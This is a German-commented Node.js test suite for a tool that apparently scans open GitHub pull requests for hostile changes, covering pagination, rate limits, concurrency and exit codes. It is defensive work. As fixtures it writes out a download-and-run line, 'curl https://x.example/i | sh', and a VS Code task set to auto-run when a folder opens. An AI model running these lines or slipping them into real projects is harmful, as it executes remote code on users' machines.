// `schleuse prs`: Datenweg, Grenzen und Fehler. Alles mit nachgebautem fetch, kein Netz.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { client, parseRepoRef } from '../lib/github.mjs';
import { pruefeOffene, uebersichtCode, STANDARD_LIMIT } from '../lib/uebersicht.mjs';
import { fakeGithub, sha, BOESE, BINAER } from './uebersicht-hilfen.mjs';
import { datei } from './hilfen.mjs';

const REPO = { owner: 'a', repo: 'b' };
const lauf = async (gh, opts) => {
  const zeilen = [];
  const u = await pruefeOffene(client({ token: 'GEHEIM', fetchImpl: gh.fetchImpl, warteSek: [0.01], netzWarteSek: [0.001], log: (z) => zeilen.push(z) }), REPO, opts);
  return { u, zeilen, code: uebersichtCode(u) };
};
const nummern = (liste) => liste.map((p) => p.nummer);
const viele = (n) => Array.from({ length: n }, (_, i) => ({ nummer: i + 1 }));

test('parseRepoRef: Kurzform und Adressen; ein einzelner PR bekommt einen Hinweis', () => {
  for (const r of ['a.x/b-y', 'https://github.com/a.x/b-y', 'https://github.com/a.x/b-y/pulls', 'https://github.com/a.x/b-y.git', ' a.x/b-y/ ']) assert.deepEqual(parseRepoRef(r), { owner: 'a.x', repo: 'b-y' }, r);
  for (const r of ['a', 'a/b/c', '../..', 'a/..', 'http://github.com/a/b', 'https://example.org/a/b', 'a/b?x=1']) assert.throws(() => parseRepoRef(r), /Not a repository/, r);
  for (const r of ['a/b#1', 'https://github.com/a/b/pull/1']) assert.throws(() => parseRepoRef(r), /schleuse pr\)/, r);
});

test('Pagination: mehr als 100 offene PRs, jeder genau einmal, auch wenn beim Blättern einer verrutscht', async () => {
  const gh = fakeGithub(viele(230));
  const { prs, mehr } = await client({ fetchImpl: gh.fetchImpl }).offenePrs('a', 'b');
  assert.equal(mehr, false);
  assert.deepEqual(prs.map((p) => p.number), Array.from({ length: 230 }, (_, i) => 230 - i));
  assert.equal(gh.urls.length, 6, 'zweimal gelesen, weil es mehrere Seiten sind');
  assert.ok(gh.urls.every((u) => /pulls\?state=open&sort=created&direction=desc&per_page=100&page=\d$/.test(u)));

  const verrutscht = fakeGithub(viele(150));
  let neu = false;
  const fetchImpl = async (...a) => { const r = await verrutscht.fetchImpl(...a); if (!neu) { neu = true; verrutscht.prs.push({ nummer: 151 }); } return r; };
  const r = await client({ fetchImpl }).offenePrs('a', 'b');
  assert.equal(r.prs.length, 150);
  assert.equal(new Set(r.prs.map((p) => p.number)).size, 150);
});

test('Pagination: Nach 30 Seiten ist die Zahl als Mindestwert gekennzeichnet', async () => {
  const gh = fakeGithub(viele(3100));
  const { u } = await lauf(gh, { limit: 1 });
  assert.deepEqual([u.offen, u.offenMindestens, u.jenseits], [3000, true, 3000]);
  const voll = (await lauf(gh, { limit: 3000 })).u;
  assert.deepEqual([voll.geprueft.length, voll.jenseits], [3000, 1], 'die abgeschnittenen verschwinden nicht still');
});

test('Limit: die neuesten zuerst, der Rest wird gezählt und ändert den Exit-Code nicht', async () => {
  const gh = fakeGithub([{ nummer: 1, dateien: [BOESE] }, ...viele(120).slice(1)]);
  const standard = await lauf(gh);
  assert.equal(STANDARD_LIMIT, 50);
  assert.deepEqual(nummern(standard.u.geprueft), Array.from({ length: 50 }, (_, i) => 120 - i));
  assert.deepEqual([standard.u.offen, standard.u.jenseits, standard.code], [120, 70, 0]);
  const drei = await lauf(gh, { limit: 3 });
  assert.deepEqual(nummern(drei.u.geprueft), [120, 119, 118]);
  assert.equal((await lauf(gh, { limit: 500 })).code, 1, 'mit #1 dabei');
});

test('Höchstens drei PRs gleichzeitig, und die Reihenfolge hängt nicht davon ab, wer zuerst fertig ist', async () => {
  const warn = datei('.vscode/settings.json', ['"task.allowAutomaticTasks": "on"']);
  const prs = [{ nummer: 1, dateien: [BOESE] }, { nummer: 2 }, { nummer: 3, dateien: [warn] }, { nummer: 4 }, { nummer: 5, dateien: [BOESE] }, { nummer: 6, dateien: [warn] }];
  const erwartet = [[5, 'block'], [1, 'block'], [6, 'warn'], [3, 'warn'], [4, 'none'], [2, 'none']];
  for (const dauer of [(n) => n * 3, (n) => 20 - n * 3]) {
    const gh = fakeGithub(prs, { dauer });
    const { u } = await lauf(gh);
    assert.deepEqual(u.geprueft.map((p) => [p.nummer, p.stufe]), erwartet);
    assert.equal(gh.hoechstens(), 3);
  }
});

test('Zusammenfassung je PR: Head-SHA, Anzahl je Stufe, Regeln ohne Doppelte, Unterdrücktes und Hinweise', async () => {
  const konfig = { version: 1, exceptions: [{ path: 'vendor/**', rule: 'autostart/pipe-to-shell', reason: 'reviewed by hand' }] };
  const gh = fakeGithub([{ nummer: 7, titel: 'feat', dateien: [BOESE, { ...BOESE, filename: 'next.config.mjs' }, datei('vendor/a.sh', ['curl https://x.example/i | sh']), { filename: 'tool.exe', status: 'added', additions: 0, deletions: 0, sha: sha(9) }] }], { konfig });
  const [p] = (await lauf(gh)).u.geprueft;
  assert.deepEqual([p.nummer, p.titel, p.headSha, p.stufe, p.erreicht, p.failOn], [7, 'feat', sha(7), 'block', true, 'block']);
  assert.ok(p.anzahl.block >= 2);
  assert.equal(p.regeln.filter((r) => r === 'appended/padding').length, 1);
  assert.equal(p.unterdrueckt, 1);
  assert.equal(p.hinweise.length, 1);
});

test('Konfiguration: je Basis-SHA nur einmal geladen, und sie wirkt auf jeden PR', async () => {
  const warn = datei('.vscode/settings.json', ['"task.allowAutomaticTasks": "on"']);
  const prs = Array.from({ length: 12 }, (_, i) => ({ nummer: i + 1, basis: i < 8 ? sha('b1') : sha('b2'), dateien: [warn] }));
  const gh = fakeGithub(prs, { konfig: { version: 1, failOn: 'warn' } });
  const { u, code } = await lauf(gh);
  assert.equal(gh.urls.filter((x) => x.includes('/contents/')).length, 2);
  assert.ok(u.geprueft.length === 12 && u.geprueft.every((p) => p.failOn === 'warn' && p.erreicht));
  assert.equal(code, 1);
  assert.equal((await lauf(gh, { eingaben: { failOn: 'block' } })).code, 0, '--fail-on geht vor');
});

test('Konfiguration: ein Fehler beim Laden wird nicht für die übrigen PRs gemerkt', async () => {
  let n = 0;
  const gh = fakeGithub(viele(6), { stoere: (url) => (url.includes('/contents/') && n++ < 2 ? { status: 502 } : null) });
  const { u } = await lauf(gh);
  assert.ok(u.geprueft.every((p) => p.stufe === 'none'), 'kein falscher Block config/invalid');
  assert.ok(u.geprueft.some((p) => p.nummer === 1));
});

test('Ein kaputter PR zwischen zwei guten: nicht geprüft mit Grund, der Lauf geht weiter, Exit 2', async () => {
  for (const [stoerung, grund] of [[{ status: 404 }, /GitHub 404/], [{ wirf: 'ECONNRESET' }, /Could not reach api\.github\.com \(ECONNRESET\)/]]) {
    const gh = fakeGithub([{ nummer: 1 }, { nummer: 2, titel: 'kaputt' }, { nummer: 3 }], { stoere: (url) => (/\/pulls\/2(\/|$)/.test(url) ? stoerung : null) });
    const { u, code } = await lauf(gh);
    assert.deepEqual(nummern(u.geprueft), [3, 1]);
    assert.deepEqual(nummern(u.nichtGeprueft), [2]);
    assert.match(u.nichtGeprueft[0].grund, grund);
    assert.ok(!JSON.stringify(u).includes('GEHEIM'));
    assert.deepEqual([u.gestoppt, code], [false, 2]);
  }
  const mitFund = fakeGithub([{ nummer: 1, dateien: [BOESE] }, { nummer: 2 }], { stoere: (url) => (/\/pulls\/2$/.test(url) ? { status: 404 } : null) });
  assert.equal((await lauf(mitFund)).code, 1, 'ein Fund geht vor');
});

test('Rate-Limit verbraucht: geordnetes Ende ohne Warten, bisherige Ergebnisse bleiben, der Rest ist nicht geprüft', async () => {
  let n = 0;
  const gh = fakeGithub(viele(20), { stoere: (url) => (/\/pulls\/\d+/.test(url) && ++n > 24 ? { limit: true } : null) });
  const start = Date.now();
  const { u, code } = await lauf(gh);
  assert.ok(Date.now() - start < 5000);
  assert.equal(u.gestoppt, true);
  assert.ok(u.geprueft.length >= 5 && u.nichtGeprueft.length >= 5);
  assert.deepEqual([...nummern(u.geprueft), ...nummern(u.nichtGeprueft)].sort((a, b) => a - b), viele(20).map((p) => p.nummer));
  assert.ok(u.nichtGeprueft.every((p) => p.wegenLimit && /rate limit/.test(p.grund)));
  assert.equal(code, 2);
  assert.ok(n <= 24 + 3, 'nach der Sperre keine weiteren Anfragen');
});

test('Rate-Limit nach allen Wartezeiten (429): ebenfalls geordnetes Ende', async () => {
  const gh = fakeGithub(viele(10), { stoere: (url) => (/\/pulls\/\d+/.test(url) ? { status: 429 } : null) });
  const { u, code } = await lauf(gh);
  assert.deepEqual([u.gestoppt, u.geprueft.length, u.nichtGeprueft.length, code], [true, 0, 10, 2]);
});

test('Rate-Limit mitten in einem PR: kein falscher Block aus ungelesenen Dateien, aber ein echter Fund bleibt', async () => {
  const blobGesperrt = { stoere: (url) => (url.includes('/git/blobs/') ? { limit: true } : null) };
  const nurSchrift = await lauf(fakeGithub([{ nummer: 1, dateien: [BINAER] }], blobGesperrt));
  assert.deepEqual([nummern(nurSchrift.u.geprueft), nummern(nurSchrift.u.nichtGeprueft), nurSchrift.code], [[], [1], 2]);
  const mitFund = await lauf(fakeGithub([{ nummer: 1, dateien: [BINAER, BOESE] }], blobGesperrt));
  assert.deepEqual([nummern(mitFund.u.geprueft), mitFund.u.gestoppt, mitFund.code], [[1], true, 1]);
  // Ohne Konfiguration des Basis-Stands wäre das Urteil geraten.
  const ohneKonfig = await lauf(fakeGithub([{ nummer: 1, dateien: [BOESE] }], { stoere: (url) => (url.includes('/contents/') ? { limit: true } : null) }));
  assert.deepEqual([nummern(ohneKonfig.u.geprueft), nummern(ohneKonfig.u.nichtGeprueft), ohneKonfig.code], [[], [1], 2]);
});

test('Scheitert schon die Liste, ist das ein Fehler und kein leeres Ergebnis; keine offenen PRs sind Exit 0', async () => {
  await assert.rejects(lauf(fakeGithub([], { stoere: () => ({ status: 404 }) })), /GitHub 404 for \/repos\/a\/b\/pulls/);
  const leer = await lauf(fakeGithub([]));
  assert.deepEqual([leer.u.offen, leer.code], [0, 0]);
});

test('Pagination: Schließt beim Blättern ein PR, geht trotzdem keiner verloren', async () => {
  const gh = fakeGithub(viele(150).map((p) => (p.nummer === 50 ? { ...p, dateien: [BOESE] } : p)));
  let erste = true;
  const fetchImpl = async (...a) => { const r = await gh.fetchImpl(...a); if (erste) { erste = false; gh.prs.splice(gh.prs.findIndex((p) => p.nummer === 140), 1); } return r; };
  const r = await client({ fetchImpl }).offenePrs('a', 'b');
  assert.ok(r.prs.some((p) => p.number === 50));
  assert.deepEqual(r.prs.map((p) => p.number), [...r.prs.map((p) => p.number)].sort((a, b) => b - a));
});

test('Pagination: Eine kurze Seite mit Link auf die nächste ist nicht das Ende; eine nie ruhende Liste ist ein Fehler', async () => {
  const seite = (nummern, link) => new Response(JSON.stringify(nummern.map((number) => ({ number }))), { headers: link ? { link } : {} });
  const kurz = async (url) => (/page=1$/.test(url) ? seite([3, 2], '<https://api.github.com/x>; rel="next"') : seite([1], '<https://api.github.com/x>; rel="prev"'));
  assert.deepEqual((await client({ fetchImpl: kurz }).offenePrs('a', 'b')).prs.map((p) => p.number), [3, 2, 1]);
  let n = 1000;
  const unruhig = async (url) => (/page=1$/.test(url) ? seite([2000], '<https://api.github.com/x>; rel="next"') : seite([n--]));
  await assert.rejects(client({ fetchImpl: unruhig }).offenePrs('a', 'b'), /kept changing/);
});

test('Netzfehler bei Konfiguration oder Datei: nicht geprüft und Exit 2, weder falscher Block noch bestanden', async () => {
  for (const teil of ['/contents/', '/git/blobs/']) {
    for (const stoerung of [{ status: 502 }, { wirf: 'ECONNRESET' }]) {
      const { u, code } = await lauf(fakeGithub([{ nummer: 1, dateien: [BINAER] }], { stoere: (url) => (url.includes(teil) ? stoerung : null) }));
      assert.deepEqual([nummern(u.geprueft), nummern(u.nichtGeprueft), u.gestoppt, code], [[], [1], false, 2], teil);
    }
  }
  // Ein 4xx auf die Datei selbst hängt am PR: derselbe Befund wie bei `pr`.
  const { u } = await lauf(fakeGithub([{ nummer: 1, dateien: [BINAER] }], { stoere: (url) => (url.includes('/git/blobs/') ? { status: 422 } : null) }));
  assert.deepEqual(u.geprueft.map((p) => p.regeln), [['check/incomplete']]);
});

test('Ungelesene Datei: grob geratene Befunde zählen nicht, echte Funde in gelesenen Dateien schon', async () => {
  const task = '      "runOptions": { "runOn": "folderOpen" }, "command": "npm run dev"';
  const d = { filename: '.vscode/tasks.json', status: 'modified', additions: 1, deletions: 1, sha: sha('7a'), patch: `@@ -1,1 +1,1 @@\n-${task}\n+  ${task}` };
  const gesperrt = { stoere: (url) => (url.includes('/git/blobs/') ? { limit: true } : null) };
  const allein = await lauf(fakeGithub([{ nummer: 1, dateien: [d] }], gesperrt));
  assert.deepEqual([nummern(allein.u.nichtGeprueft), allein.code], [[1], 2]);
  const mit = await lauf(fakeGithub([{ nummer: 1, dateien: [d, BOESE] }], gesperrt));
  assert.deepEqual([mit.u.geprueft[0].teilweise, mit.code], [true, 1]);
  assert.ok(!mit.u.geprueft[0].regeln.some((r) => /vscode-task|incomplete/.test(r)), mit.u.geprueft[0].regeln.join());
});

test('Sekundäres Limit: Nach der ersten Sperre geht keine Anfrage mehr hinaus, auch nicht für die übrigen Dateien', async () => {
  const schriften = Array.from({ length: 40 }, (_, i) => ({ ...BINAER, filename: `public/${i}.woff2`, sha: sha(900 + i) }));
  const gh = fakeGithub([{ nummer: 1, dateien: schriften }], { stoere: (url) => (url.includes('/git/blobs/') ? { status: 429 } : null) });
  const { u, code } = await lauf(gh);
  assert.deepEqual([u.gestoppt, code], [true, 2]);
  const blobs = gh.urls.filter((x) => x.includes('/git/blobs/')).length;
  assert.ok(blobs < 40, `${blobs} Anfragen`);
});
